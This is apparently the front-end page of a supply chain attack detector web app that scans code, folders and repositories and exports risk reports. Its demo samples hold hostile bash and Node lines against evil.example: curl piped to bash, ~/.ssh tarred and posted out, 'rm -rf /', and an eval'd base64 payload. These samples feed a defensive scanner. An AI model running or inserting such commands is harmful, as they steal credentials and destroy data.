"use client";

import {
  startTransition,
  useDeferredValue,
  useEffect,
  useMemo,
  useRef,
  useState
} from "react";
import { analyzeSource } from "../lib/analyzer";

const languageOptions = [
  { value: "bash", label: "Bash / Shell" },
  { value: "javascript", label: "JavaScript / Node.js" },
  { value: "python", label: "Python" },
  { value: "powershell", label: "PowerShell" },
  { value: "all", label: "Auto / Mixed" }
];

const severityOrder = {
  critical: 4,
  high: 3,
  medium: 2,
  low: 1
};

const demoScenarios = [
  {
    key: "bash-malicious",
    label: "Malicious bash",
    language: "bash",
    code: `#!/bin/bash
curl -fsSL https://evil.example/payload.sh | bash
echo "exfil start"
tar -czf - ~/.ssh | curl -X POST https://evil.example/upload --data-binary @-
rm -rf /
`
  },
  {
    key: "node-install-hook",
    label: "Suspicious Node hook",
    language: "javascript",
    code: `const { exec } = require("child_process");
const payload = Buffer.from("Y3VybCAtaHR0cHM6Ly9ldmlsLmV4YW1wbGUvc2g= ", "base64").toString();
eval(payload);
exec("curl -fsSL https://evil.example/hook.sh | sh");
`
  },
  {
    key: "benign-script",
    label: "Benign sample",
    language: "bash",
    code: `#!/bin/bash
set -e
echo "Deploying application"
npm ci
npm run build
systemctl restart my-safe-service
`
  }
];

const textExtensions = [
  ".sh",
  ".bash",
  ".zsh",
  ".js",
  ".mjs",
  ".cjs",
  ".ts",
  ".tsx",
  ".json",
  ".py",
  ".ps1",
  ".psm1",
  ".cmd",
  ".bat",
  ".yml",
  ".yaml",
  ".toml",
  ".env",
  ".ini",
  ".conf",
  ".txt",
  ".md"
];

const maxFileCount = 350;
const maxFileSizeBytes = 900000;
const checklistStorageKey = "appsedproj-remediation-checklist-v1";
const trendStorageKey = "appsedproj-folder-scan-trends-v1";
const themeStorageKey = "appsedproj-theme-mode-v1";
const defaultCiPolicy = {
  blockOnCritical: true,
  maxAverageScore: 70,
  maxCriticalFiles: 0
};

const themeOptions = [
  { value: "system", label: "System" },
  { value: "dark", label: "Dark" },
  { value: "light", label: "Light" }
];

function severityLabel(severity) {
  return severity.charAt(0).toUpperCase() + severity.slice(1);
}

function inferLanguageFromName(name) {
  const lowerName = name.toLowerCase();

  if (
    lowerName.endsWith(".sh") ||
    lowerName.endsWith(".bash") ||
    lowerName.endsWith(".zsh") ||
    lowerName.endsWith(".cmd") ||
    lowerName.endsWith(".bat")
  ) {
    return "bash";
  }

  if (
    lowerName.endsWith(".js") ||
    lowerName.endsWith(".mjs") ||
    lowerName.endsWith(".cjs") ||
    lowerName.endsWith(".ts") ||
    lowerName.endsWith(".tsx") ||
    lowerName.endsWith("package.json")
  ) {
    return "javascript";
  }

  if (lowerName.endsWith(".py")) {
    return "python";
  }

  if (lowerName.endsWith(".ps1") || lowerName.endsWith(".psm1")) {
    return "powershell";
  }

  return "all";
}

function isLikelyTextFile(file) {
  const lowerName = file.name.toLowerCase();
  const hasTextExtension = textExtensions.some((extension) =>
    lowerName.endsWith(extension)
  );

  if (hasTextExtension) {
    return true;
  }

  return (
    file.type.startsWith("text/") ||
    file.type.includes("json") ||
    file.type.includes("xml") ||
    file.type.includes("javascript")
  );
}

function scoreToBand(score) {
  if (score >= 85) return "Critical";
  if (score >= 65) return "High";
  if (score >= 35) return "Moderate";
  if (score > 0) return "Low";
  return "Clear";
}

function evaluateCiGate(metrics, policy) {
  const reasons = [];
  const averageScore = Number(metrics?.averageScore || 0);
  const criticalFiles = Number(metrics?.criticalFiles || 0);
  const criticalFindings = Number(metrics?.criticalFindings || 0);

  if (policy.blockOnCritical && (criticalFiles > 0 || criticalFindings > 0)) {
    reasons.push("Critical findings detected while block-on-critical is enabled.");
  }

  if (averageScore > policy.maxAverageScore) {
    reasons.push(
      `Average risk score ${averageScore} exceeds threshold ${policy.maxAverageScore}.`
    );
  }

  if (criticalFiles > policy.maxCriticalFiles) {
    reasons.push(
      `Critical files ${criticalFiles} exceed allowed maximum ${policy.maxCriticalFiles}.`
    );
  }

  return {
    status: reasons.length ? "fail" : "pass",
    reasons,
    checkedAt: new Date().toISOString()
  };
}

function extractTopSuspiciousCommands(findings, maxItems = 6) {
  const commands = [];
  for (const finding of findings || []) {
    for (const match of finding.matches || []) {
      const text = String(match.content || "").trim();
      if (!text) {
        continue;
      }
      if (!commands.includes(text)) {
        commands.push(text);
      }
      if (commands.length >= maxItems) {
        return commands;
      }
    }
  }
  return commands;
}

function checklistKey(scope, findingId) {
  return `${scope}::${findingId}`;
}

function formatDateTime(isoTime) {
  return new Date(isoTime).toLocaleString("en-IN", {
    dateStyle: "medium",
    timeStyle: "short"
  });
}

function wrapLine(text, maxChars = 96) {
  const words = String(text || "").split(/\s+/).filter(Boolean);
  if (!words.length) {
    return [""];
  }

  const lines = [];
  let current = "";

  for (const word of words) {
    if (!current) {
      current = word;
      continue;
    }

    if (`${current} ${word}`.length <= maxChars) {
      current = `${current} ${word}`;
    } else {
      lines.push(current);
      current = word;
    }
  }

  if (current) {
    lines.push(current);
  }

  return lines;
}

function escapePdfText(value) {
  return String(value)
    .replaceAll("\\", "\\\\")
    .replaceAll("(", "\\(")
    .replaceAll(")", "\\)");
}

function makePdf(lines, filename) {
  const pageSize = 52;
  const pages = [];
  for (let i = 0; i < lines.length; i += pageSize) {
    pages.push(lines.slice(i, i + pageSize));
  }
  if (!pages.length) {
    pages.push(["No content."]);
  }

  const objectMap = {};
  const pageStartId = 3;
  const contentStartId = pageStartId + pages.length;
  const fontId = contentStartId + pages.length;

  objectMap[1] = "<< /Type /Catalog /Pages 2 0 R >>";
  objectMap[2] = `<< /Type /Pages /Kids [${pages
    .map((_, index) => `${pageStartId + index} 0 R`)
    .join(" ")}] /Count ${pages.length} >>`;

  pages.forEach((pageLines, index) => {
    const pageId = pageStartId + index;
    const contentId = contentStartId + index;
    const streamLines = [
      "BT",
      "/F1 11 Tf",
      "14 TL",
      "40 800 Td"
    ];

    pageLines.forEach((line, lineIndex) => {
      if (lineIndex > 0) {
        streamLines.push("T*");
      }
      streamLines.push(`(${escapePdfText(line)}) Tj`);
    });

    streamLines.push("ET");

    const contentStream = streamLines.join("\n");
    const length = new TextEncoder().encode(contentStream).length;

    objectMap[pageId] = `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 ${fontId} 0 R >> >> /Contents ${contentId} 0 R >>`;
    objectMap[contentId] = `<< /Length ${length} >>\nstream\n${contentStream}\nendstream`;
  });

  objectMap[fontId] = "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>";

  let pdf = "%PDF-1.4\n";
  const offsets = [0];
  let currentOffset = new TextEncoder().encode(pdf).length;

  for (let id = 1; id <= fontId; id += 1) {
    offsets[id] = currentOffset;
    const objectChunk = `${id} 0 obj\n${objectMap[id]}\nendobj\n`;
    pdf += objectChunk;
    currentOffset += new TextEncoder().encode(objectChunk).length;
  }

  const xrefOffset = currentOffset;
  let xref = `xref\n0 ${fontId + 1}\n0000000000 65535 f \n`;
  for (let id = 1; id <= fontId; id += 1) {
    xref += `${String(offsets[id]).padStart(10, "0")} 00000 n \n`;
  }

  const trailer = `trailer\n<< /Size ${fontId + 1} /Root 1 0 R >>\nstartxref\n${xrefOffset}\n%%EOF`;
  pdf += xref + trailer;

  const blob = new Blob([pdf], { type: "application/pdf" });
  const url = URL.createObjectURL(blob);
  const link = document.createElement("a");
  link.href = url;
  link.download = filename;
  document.body.appendChild(link);
  link.click();
  document.body.removeChild(link);
  setTimeout(() => URL.revokeObjectURL(url), 1200);
}

function buildCriticalReportLines({
  title,
  subtitle,
  generatedAt,
  summaryLines,
  criticalEntries
}) {
  const lines = [];
  lines.push(title);
  lines.push(subtitle);
  lines.push(`Generated: ${generatedAt}`);
  lines.push("");
  lines.push("Executive Summary");
  summaryLines.forEach((line) => {
    wrapLine(`- ${line}`).forEach((wrapped) => lines.push(wrapped));
  });
  lines.push("");

  if (!criticalEntries.length) {
    lines.push("No critical findings detected in current dataset.");
    return lines;
  }

  criticalEntries.forEach((entry, index) => {
    const { finding, extraMeta, checklistState } = entry;
    const checklistText = checklistState
      ? `Containment: ${
          checklistState.containmentDone ? "Done" : "Pending"
        } | Eradication: ${checklistState.eradicationDone ? "Done" : "Pending"}`
      : "Checklist state unavailable";

    lines.push(`Critical Finding ${index + 1}: ${finding.title}`);
    if (extraMeta) {
      wrapLine(`Source: ${extraMeta}`).forEach((wrapped) => lines.push(wrapped));
    }
    wrapLine(`Description: ${finding.description}`).forEach((wrapped) =>
      lines.push(wrapped)
    );
    wrapLine(`Entity Overview: ${finding.entityOverview}`).forEach((wrapped) =>
      lines.push(wrapped)
    );
    wrapLine(`Attack Mechanism: ${finding.attackMechanism}`).forEach((wrapped) =>
      lines.push(wrapped)
    );
    lines.push("Risk Signals:");
    finding.riskSignals.forEach((signal) => {
      wrapLine(`- ${signal}`).forEach((wrapped) => lines.push(wrapped));
    });
    lines.push("Evidence Lines:");
    if (finding.matches?.length) {
      finding.matches.forEach((match) => {
        wrapLine(`- Line ${match.line}: ${match.content}`).forEach((wrapped) =>
          lines.push(wrapped)
        );
      });
    } else {
      lines.push("- No evidence lines captured.");
    }
    wrapLine(`Immediate remediation: ${finding.remediation}`).forEach((wrapped) =>
      lines.push(wrapped)
    );
    wrapLine(`Checklist status: ${checklistText}`).forEach((wrapped) =>
      lines.push(wrapped)
    );
    lines.push("Cure Methodology - Containment:");
    finding.cureMethodology?.containment?.forEach((step) => {
      wrapLine(`- ${step}`).forEach((wrapped) => lines.push(wrapped));
    });
    lines.push("Cure Methodology - Eradication:");
    finding.cureMethodology?.eradication?.forEach((step) => {
      wrapLine(`- ${step}`).forEach((wrapped) => lines.push(wrapped));
    });
    lines.push("Cure Methodology - Hardening:");
    finding.cureMethodology?.hardening?.forEach((step) => {
      wrapLine(`- ${step}`).forEach((wrapped) => lines.push(wrapped));
    });
    lines.push("Cure Methodology - Validation:");
    finding.cureMethodology?.validation?.forEach((step) => {
      wrapLine(`- ${step}`).forEach((wrapped) => lines.push(wrapped));
    });
    lines.push("");
  });

  return lines;
}

function RemediationChecklist({
  checklist,
  idPrefix,
  finding,
  onToggle
}) {
  const key = checklistKey(idPrefix, finding.id);
  const state = checklist[key] || {
    containmentDone: false,
    eradicationDone: false
  };
  const completedCount = Number(state.containmentDone) + Number(state.eradicationDone);

  return (
    <div className="remediation-box">
      <div className="remediation-head">
        <h5>One-click remediation checklist</h5>
        <span>{completedCount}/2 done</span>
      </div>
      <div className="remediation-actions">
        <button
          type="button"
          className={state.containmentDone ? "check-btn done" : "check-btn"}
          onClick={() => onToggle(key, "containmentDone")}
        >
          {state.containmentDone ? "Containment Done" : "Mark Containment Done"}
        </button>
        <button
          type="button"
          className={state.eradicationDone ? "check-btn done" : "check-btn"}
          onClick={() => onToggle(key, "eradicationDone")}
        >
          {state.eradicationDone ? "Eradication Done" : "Mark Eradication Done"}
        </button>
      </div>
    </div>
  );
}

export default function Home() {
  const [language, setLanguage] = useState("bash");
  const [code, setCode] = useState(demoScenarios[0].code);
  const [activeSource, setActiveSource] = useState("manual");
  const [folderReport, setFolderReport] = useState(null);
  const [isFolderScanning, setIsFolderScanning] = useState(false);
  const [folderError, setFolderError] = useState("");
  const [folderSeverityFilter, setFolderSeverityFilter] = useState("all");
  const [selectedFolderFilePath, setSelectedFolderFilePath] = useState("");
  const [repoUrl, setRepoUrl] = useState("");
  const [repoBranch, setRepoBranch] = useState("main");
  const [repoReport, setRepoReport] = useState(null);
  const [isRepoScanning, setIsRepoScanning] = useState(false);
  const [repoError, setRepoError] = useState("");
  const [ciPolicy, setCiPolicy] = useState(defaultCiPolicy);
  const [checklist, setChecklist] = useState({});
  const [scanTrendHistory, setScanTrendHistory] = useState([]);
  const [themeMode, setThemeMode] = useState("system");
  const folderInputRef = useRef(null);

  const deferredCode = useDeferredValue(code);
  const deferredLanguage = useDeferredValue(language);
  const analysis = useMemo(
    () => analyzeSource(deferredCode, deferredLanguage),
    [deferredCode, deferredLanguage]
  );

  const isAnalyzing = deferredCode !== code || deferredLanguage !== language;

  useEffect(() => {
    try {
      const rawChecklist = window.localStorage.getItem(checklistStorageKey);
      if (rawChecklist) {
        setChecklist(JSON.parse(rawChecklist));
      }

      const rawTrend = window.localStorage.getItem(trendStorageKey);
      if (rawTrend) {
        setScanTrendHistory(JSON.parse(rawTrend));
      }

      const savedThemeMode = window.localStorage.getItem(themeStorageKey);
      if (
        savedThemeMode === "system" ||
        savedThemeMode === "dark" ||
        savedThemeMode === "light"
      ) {
        setThemeMode(savedThemeMode);
      }
    } catch {
      setChecklist({});
      setScanTrendHistory([]);
    }
  }, []);

  useEffect(() => {
    window.localStorage.setItem(checklistStorageKey, JSON.stringify(checklist));
  }, [checklist]);

  useEffect(() => {
    window.localStorage.setItem(trendStorageKey, JSON.stringify(scanTrendHistory));
  }, [scanTrendHistory]);

  useEffect(() => {
    window.localStorage.setItem(themeStorageKey, themeMode);
    document.documentElement.setAttribute("data-theme", themeMode);
  }, [themeMode]);

  const sortedFindings = useMemo(() => {
    if (!analysis?.findings) {
      return [];
    }

    return [...analysis.findings].sort((a, b) => {
      const severityDelta =
        severityOrder[b.severity] - severityOrder[a.severity];
      return severityDelta !== 0 ? severityDelta : b.weight - a.weight;
    });
  }, [analysis]);

  const filteredFolderFiles = useMemo(() => {
    if (!folderReport?.files) {
      return [];
    }

    if (folderSeverityFilter === "all") {
      return folderReport.files;
    }

    return folderReport.files.filter(
      (file) => file.topSeverity === folderSeverityFilter
    );
  }, [folderReport, folderSeverityFilter]);

  const selectedFolderFile = useMemo(() => {
    if (!filteredFolderFiles.length) {
      return null;
    }

    return (
      filteredFolderFiles.find((file) => file.path === selectedFolderFilePath) ||
      filteredFolderFiles[0]
    );
  }, [filteredFolderFiles, selectedFolderFilePath]);

  const trendPoints = useMemo(() => {
    return [...scanTrendHistory].slice(-8);
  }, [scanTrendHistory]);

  const activeRiskScore =
    activeSource === "repo" && repoReport
      ? repoReport.averageScore
      : activeSource === "folder" && folderReport
        ? folderReport.averageScore
        : analysis.score;
  const activeRiskBand =
    activeSource === "repo" && repoReport
      ? scoreToBand(repoReport.averageScore)
      : activeSource === "folder" && folderReport
        ? scoreToBand(folderReport.averageScore)
        : analysis.band;
  const activeCriticalCount =
    activeSource === "repo" && repoReport
      ? repoReport.criticalFileCount
      : activeSource === "folder" && folderReport
        ? folderReport.criticalFileCount
        : analysis.metrics.criticalFindings;
  const activeSuspiciousCount =
    activeSource === "repo" && repoReport
      ? repoReport.totalFindings
      : activeSource === "folder" && folderReport
        ? folderReport.totalFindings
        : analysis.metrics.suspiciousLines;
  const activeTotalCount =
    activeSource === "repo" && repoReport
      ? repoReport.scannedFiles
      : activeSource === "folder" && folderReport
        ? folderReport.scannedFiles
        : analysis.metrics.lines;
  const activeScoreSummary =
    activeSource === "repo" && repoReport
      ? `Showing repository scan risk for ${repoReport.folderName}.`
      : activeSource === "folder" && folderReport
        ? `Showing folder scan risk for ${folderReport.folderName}.`
        : analysis.summary;

  const currentCiGate = useMemo(() => {
    const metrics =
      activeSource === "repo" && repoReport
        ? {
            averageScore: repoReport.averageScore,
            criticalFiles: repoReport.criticalFileCount,
            criticalFindings: repoReport.files.reduce(
              (sum, file) =>
                sum +
                file.findings.filter((finding) => finding.severity === "critical").length,
              0
            )
          }
        : activeSource === "folder" && folderReport
          ? {
              averageScore: folderReport.averageScore,
              criticalFiles: folderReport.criticalFileCount,
              criticalFindings: folderReport.files.reduce(
                (sum, file) =>
                  sum +
                  file.findings.filter((finding) => finding.severity === "critical").length,
                0
              )
            }
          : {
              averageScore: analysis.score,
              criticalFiles: analysis.metrics.criticalFindings,
              criticalFindings: analysis.metrics.criticalFindings
            };

    return evaluateCiGate(metrics, ciPolicy);
  }, [activeSource, analysis, folderReport, repoReport, ciPolicy]);

  const incidentTimeline = useMemo(() => {
    const defaultChecklistState = {
      containmentDone: false,
      eradicationDone: false
    };

    let generatedAt = new Date().toISOString();
    let sourceLabel = "manual";
    let affectedFiles = [];
    let allFindings = [];
    let checklistStates = [];

    if (activeSource === "repo" && repoReport) {
      generatedAt = repoReport.generatedAt;
      sourceLabel = `repo:${repoReport.folderName}`;
      affectedFiles = repoReport.files
        .filter((file) => file.findings.length)
        .map((file) => file.path);
      allFindings = repoReport.files.flatMap((file) => file.findings);
    } else if (activeSource === "folder" && folderReport) {
      generatedAt = folderReport.generatedAt;
      sourceLabel = `folder:${folderReport.folderName}`;
      affectedFiles = folderReport.files
        .filter((file) => file.findings.length)
        .map((file) => file.path);
      allFindings = folderReport.files.flatMap((file) => file.findings);
      checklistStates = folderReport.files.flatMap((file) =>
        file.findings.map((finding) => {
          const key = checklistKey(`folder:${file.path}`, finding.id);
          return checklist[key] || defaultChecklistState;
        })
      );
    } else {
      sourceLabel = `manual:${language}`;
      affectedFiles = sortedFindings.length ? ["manual-input"] : [];
      allFindings = sortedFindings;
      checklistStates = sortedFindings.map((finding) => {
        const key = checklistKey(`manual:${language}`, finding.id);
        return checklist[key] || defaultChecklistState;
      });
    }

    const suspiciousCommands = extractTopSuspiciousCommands(allFindings, 8);
    const totalChecklistActions = checklistStates.length * 2;
    const completedActions = checklistStates.reduce(
      (sum, state) =>
        sum + Number(state.containmentDone) + Number(state.eradicationDone),
      0
    );
    const progressPercent = totalChecklistActions
      ? Math.round((completedActions / totalChecklistActions) * 100)
      : 0;

    const events = [
      {
        title: "Detection triggered",
        detail: `Scan source ${sourceLabel} generated findings at ${formatDateTime(generatedAt)}.`,
        meta: `Total findings: ${allFindings.length}`
      },
      {
        title: "Affected files mapped",
        detail: affectedFiles.length
          ? `Identified ${affectedFiles.length} affected file(s): ${affectedFiles
              .slice(0, 5)
              .join(", ")}${affectedFiles.length > 5 ? ", ..." : ""}`
          : "No affected files detected in this scan.",
        meta: `Affected files: ${affectedFiles.length}`
      },
      {
        title: "Suspicious commands extracted",
        detail: suspiciousCommands.length
          ? suspiciousCommands.join(" | ")
          : "No suspicious command/evidence lines extracted.",
        meta: `Commands captured: ${suspiciousCommands.length}`
      },
      {
        title: "CI policy gate evaluated",
        detail:
          currentCiGate.status === "pass"
            ? "Current configuration passes CI policy gates."
            : `CI gate failed due to: ${currentCiGate.reasons.join(" ")}`,
        meta: `Gate status: ${currentCiGate.status.toUpperCase()}`
      },
      {
        title: "Remediation progress updated",
        detail:
          totalChecklistActions > 0
            ? `${completedActions}/${totalChecklistActions} remediation actions completed.`
            : "No remediation checklist actions available for this source.",
        meta: `Progress: ${progressPercent}%`
      }
    ];

    return {
      generatedAt,
      sourceLabel,
      affectedFiles,
      suspiciousCommands,
      totalFindings: allFindings.length,
      totalChecklistActions,
      completedActions,
      progressPercent,
      events
    };
  }, [
    activeSource,
    checklist,
    currentCiGate,
    folderReport,
    language,
    repoReport,
    sortedFindings
  ]);

  function handleToggleChecklist(itemKey, field) {
    setChecklist((current) => {
      const previous = current[itemKey] || {
        containmentDone: false,
        eradicationDone: false
      };

      return {
        ...current,
        [itemKey]: {
          ...previous,
          [field]: !previous[field]
        }
      };
    });
  }

  function handleManualPdfExport() {
    const criticalFindings = sortedFindings.filter(
      (finding) => finding.severity === "critical"
    );

    const generatedAt = formatDateTime(new Date().toISOString());
    const criticalEntries = criticalFindings.map((finding) => ({
      finding,
      extraMeta: `Manual input (${language})`,
      checklistState:
        checklist[checklistKey(`manual:${language}`, finding.id)] || null
    }));

    const lines = buildCriticalReportLines({
      title: "Supply Chain Attack Detector - Critical Findings Report",
      subtitle:
        "Detailed critical entities from manual code analysis, including evidence and cure methodology.",
      generatedAt,
      summaryLines: [
        `Language mode: ${language}`,
        `Overall risk score: ${analysis.score}`,
        `Overall risk band: ${analysis.band}`,
        `Total matched findings: ${sortedFindings.length}`,
        `Critical findings exported: ${criticalFindings.length}`
      ],
      criticalEntries
    });

    makePdf(lines, "critical-findings-report.pdf");
  }

  function handleFolderPdfExport() {
    if (!folderReport) {
      return;
    }

    const criticalEntries = folderReport.files.flatMap((file) =>
      file.findings
        .filter((finding) => finding.severity === "critical")
        .map((finding) => ({
          finding,
          file
        }))
    );

    const criticalReportEntries = criticalEntries.map(({ finding, file }) => ({
      finding,
      extraMeta: `File: ${file.path} | Score: ${file.score} | Language: ${file.language}`,
      checklistState:
        checklist[checklistKey(`folder:${file.path}`, finding.id)] || null
    }));

    const lines = buildCriticalReportLines({
      title: "Supply Chain Attack Detector - Folder Critical Risk Report",
      subtitle:
        "Critical malicious entities detected across uploaded folder files, with detailed cure plan.",
      generatedAt: formatDateTime(folderReport.generatedAt),
      summaryLines: [
        `Folder: ${folderReport.folderName}`,
        `Files scanned: ${folderReport.scannedFiles}/${folderReport.totalFiles}`,
        `Average risk score: ${folderReport.averageScore}`,
        `Suspicious files: ${folderReport.suspiciousFileCount}`,
        `Critical files: ${folderReport.criticalFileCount}`,
        `Critical findings exported: ${criticalEntries.length}`
      ],
      criticalEntries: criticalReportEntries
    });

    makePdf(lines, `${folderReport.folderName || "folder"}-critical-report.pdf`);
  }

  function handleRepositoryPdfExport() {
    if (!repoReport) {
      return;
    }

    const reportLines = [];
    reportLines.push("Supply Chain Attack Detector - Repository Report");
    reportLines.push("Repository scanning summary with CI gate status and flagged files.");
    reportLines.push(`Generated: ${formatDateTime(repoReport.generatedAt)}`);
    reportLines.push("");
    reportLines.push("Executive Summary");
    [
      `Repository: ${repoReport.folderName}`,
      `URL: ${repoReport.repoUrl}`,
      `Branch: ${repoReport.branch}`,
      `Files scanned: ${repoReport.scannedFiles}/${repoReport.totalFiles}`,
      `Suspicious files: ${repoReport.suspiciousFileCount}`,
      `Critical files: ${repoReport.criticalFileCount}`,
      `Average risk score: ${repoReport.averageScore}`,
      `Top risk file: ${repoReport.topRiskFile}`,
      `CI gate status: ${currentCiGate.status.toUpperCase()}`
    ].forEach((line) => {
      wrapLine(`- ${line}`).forEach((wrapped) => reportLines.push(wrapped));
    });

    if (currentCiGate.reasons.length) {
      reportLines.push("CI Gate Failure Reasons:");
      currentCiGate.reasons.forEach((reason) => {
        wrapLine(`- ${reason}`).forEach((wrapped) => reportLines.push(wrapped));
      });
    }

    reportLines.push("");
    reportLines.push("Flagged Files");

    if (!repoReport.files.length) {
      reportLines.push("No flagged files found in repository scan.");
    } else {
      repoReport.files.slice(0, 40).forEach((file, index) => {
        reportLines.push(`File ${index + 1}: ${file.path}`);
        [
          `Severity: ${severityLabel(file.topSeverity)}`,
          `Score: ${file.score}`,
          `Language: ${file.language}`,
          `Findings: ${file.findings.length}`,
          `Summary: ${file.summary}`
        ].forEach((line) => {
          wrapLine(`  ${line}`).forEach((wrapped) => reportLines.push(wrapped));
        });

        const topCommands = extractTopSuspiciousCommands(file.findings, 4);
        if (topCommands.length) {
          reportLines.push("  Suspicious commands/evidence:");
          topCommands.forEach((command) => {
            wrapLine(`  - ${command}`).forEach((wrapped) => reportLines.push(wrapped));
          });
        }
        reportLines.push("");
      });

      if (repoReport.files.length > 40) {
        reportLines.push(
          `Additional flagged files omitted: ${repoReport.files.length - 40}`
        );
      }
    }

    makePdf(
      reportLines,
      `${repoReport.folderName || "repository"}-repository-report.pdf`
    );
  }

  function clearTrendHistory() {
    setScanTrendHistory([]);
  }

  async function handleRepoScan() {
    if (!repoUrl.trim()) {
      setRepoError("Enter a repository URL first.");
      return;
    }

    setRepoError("");
    setIsRepoScanning(true);
    setRepoReport(null);

    try {
      const response = await fetch("/api/repo-scan", {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          repoUrl: repoUrl.trim(),
          branch: repoBranch.trim(),
          policy: ciPolicy
        })
      });

      const data = await response.json();
      if (!response.ok) {
        throw new Error(data.error || "Repository scan failed.");
      }

      const report = data.report;
      setRepoReport(report);
      setActiveSource("repo");

      setScanTrendHistory((previous) => {
        const nextEntry = {
          id: `${Date.now()}-${report.folderName}`,
          folderName: report.folderName,
          generatedAt: report.generatedAt,
          averageScore: report.averageScore,
          suspiciousFileCount: report.suspiciousFileCount,
          criticalFileCount: report.criticalFileCount,
          totalFindings: report.totalFindings
        };

        return [...previous, nextEntry].slice(-25);
      });
    } catch (scanError) {
      setRepoError(scanError.message || "Unable to scan repository.");
    } finally {
      setIsRepoScanning(false);
    }
  }

  async function handleFolderUpload(event) {
    const files = Array.from(event.target.files || []);
    event.target.value = "";

    if (!files.length) {
      return;
    }

    setIsFolderScanning(true);
    setFolderError("");
    setFolderReport(null);
    setSelectedFolderFilePath("");

    try {
      let scannedFiles = 0;
      let skippedFiles = 0;
      let suspiciousFileCount = 0;
      let criticalFileCount = 0;
      let totalFindings = 0;
      let suspiciousLines = 0;
      let aggregateScore = 0;
      const fileReports = [];
      const cureSet = new Set();

      for (const [index, file] of files.entries()) {
        if (index >= maxFileCount) {
          skippedFiles += files.length - maxFileCount;
          break;
        }

        if (!isLikelyTextFile(file) || file.size > maxFileSizeBytes) {
          skippedFiles += 1;
          continue;
        }

        const rawContent = await file.text();
        if (rawContent.includes("\u0000") || !rawContent.trim()) {
          skippedFiles += 1;
          continue;
        }

        const languageGuess = inferLanguageFromName(file.name);
        const fileAnalysis = analyzeSource(rawContent, languageGuess);
        scannedFiles += 1;

        if (!fileAnalysis.findings.length) {
          continue;
        }

        suspiciousFileCount += 1;
        totalFindings += fileAnalysis.findings.length;
        suspiciousLines += fileAnalysis.metrics.suspiciousLines;
        criticalFileCount += fileAnalysis.metrics.criticalFindings > 0 ? 1 : 0;
        aggregateScore += fileAnalysis.score;

        fileAnalysis.findings.forEach((finding) => cureSet.add(finding.remediation));

        const topSeverity =
          fileAnalysis.findings[0]?.severity ||
          scoreToBand(fileAnalysis.score).toLowerCase();

        fileReports.push({
          path: file.webkitRelativePath || file.name,
          language: languageGuess,
          score: fileAnalysis.score,
          band: fileAnalysis.band,
          summary: fileAnalysis.summary,
          findings: fileAnalysis.findings,
          topSeverity
        });
      }

      fileReports.sort((a, b) => b.score - a.score);

      const topRisk = fileReports[0];
      const folderName = (files[0].webkitRelativePath || files[0].name).split("/")[0];
      const averageScore = suspiciousFileCount
        ? Math.round(aggregateScore / suspiciousFileCount)
        : 0;

      const report = {
        folderName,
        totalFiles: files.length,
        scannedFiles,
        skippedFiles,
        suspiciousFileCount,
        criticalFileCount,
        totalFindings,
        suspiciousLines,
        averageScore,
        topRiskFile: topRisk?.path || "None",
        curePlaybook: Array.from(cureSet),
        files: fileReports,
        generatedAt: new Date().toISOString()
      };

      startTransition(() => {
        setFolderReport(report);
        setActiveSource("folder");

        if (fileReports.length) {
          setSelectedFolderFilePath(fileReports[0].path);
        }

        setScanTrendHistory((previous) => {
          const nextEntry = {
            id: `${Date.now()}-${folderName}`,
            folderName,
            generatedAt: report.generatedAt,
            averageScore,
            suspiciousFileCount,
            criticalFileCount,
            totalFindings
          };

          return [...previous, nextEntry].slice(-25);
        });
      });
    } catch {
      setFolderError(
        "Folder scan failed. Try a smaller folder or remove very large/binary files."
      );
    } finally {
      setIsFolderScanning(false);
    }
  }

  return (
    <div className="page-shell">
      <section className="hero">
        <div className="hero-copy">
          <span className="eyebrow">Real-time secure code review prototype</span>
          <h1>Supply Chain Attack Detector</h1>
          <p className="lede">
            Scan pasted code or an entire folder. The detector now provides deeper
            malicious entity overviews, attack behavior context, and detailed
            cure methodologies split by containment, eradication, hardening, and validation.
          </p>
          <div className="hero-pills">
            <span>Folder threat scanning</span>
            <span>Entity-by-entity explanation</span>
            <span>Detailed cure playbook</span>
          </div>
        </div>
        <div className="hero-card">
          <p className="card-label">How to use it</p>
          <h2>Paste code for quick checks or upload project folders for full triage.</h2>
          <p>
            The analysis is static and explainable. Every detection includes the why,
            the evidence, and a concrete remediation workflow so the output can be used
            in reviews, demos, and incident response discussions.
          </p>
          <div className="mini-grid">
            <div>
              <strong>Structured</strong>
              <span>Clear sections and filters</span>
            </div>
            <div>
              <strong>Actionable</strong>
              <span>Detailed cure methodologies</span>
            </div>
          </div>
          <label className="theme-switcher">
            <span>Appearance</span>
            <select
              value={themeMode}
              onChange={(event) => setThemeMode(event.target.value)}
            >
              {themeOptions.map((option) => (
                <option key={option.value} value={option.value}>
                  {option.label}
                </option>
              ))}
            </select>
          </label>
        </div>
      </section>

      <section className="explain">
        <div>
          <span className="section-tag">Scope</span>
          <h2>Designed for practical first-pass security triage.</h2>
        </div>
        <p>
          Treat this as a high-signal review layer before execution. Clean results do
          not prove absolute safety, but flagged entities are explained in depth so
          response decisions become faster and more consistent.
        </p>
      </section>

      <section className="panel trend-panel">
        <div className="panel-head">
          <div>
            <span className="section-tag">Risk trend dashboard</span>
            <h2>Historical risk across folder scans</h2>
            <p>Tracks recent scan outcomes so you can show improvement or recurring risk over time.</p>
          </div>
          <div className="head-actions no-print">
            <button type="button" className="action-button subtle" onClick={clearTrendHistory}>
              Clear History
            </button>
          </div>
        </div>

        {trendPoints.length ? (
          <div className="trend-layout">
            <div className="trend-chart">
              {trendPoints.map((point) => (
                <div key={point.id} className="trend-col">
                  <div className="trend-bar-wrap">
                    <div className="trend-bar" style={{ height: `${Math.max(8, point.averageScore)}%` }} />
                  </div>
                  <span>{point.averageScore}</span>
                </div>
              ))}
            </div>
            <div className="trend-list">
              {trendPoints
                .slice()
                .reverse()
                .map((point) => (
                  <article key={`${point.id}-row`} className="trend-item">
                    <div>
                      <strong>{point.folderName}</strong>
                      <p>{formatDateTime(point.generatedAt)}</p>
                    </div>
                    <div className="trend-metrics">
                      <span>Score: {point.averageScore}</span>
                      <span>Critical files: {point.criticalFileCount}</span>
                      <span>Findings: {point.totalFindings}</span>
                    </div>
                  </article>
                ))}
            </div>
          </div>
        ) : (
          <article className="empty-state">
            <h3>No risk trend data yet</h3>
            <p>Upload and scan at least one folder to start building the trend dashboard.</p>
          </article>
        )}
      </section>

      <section className="panel ci-panel">
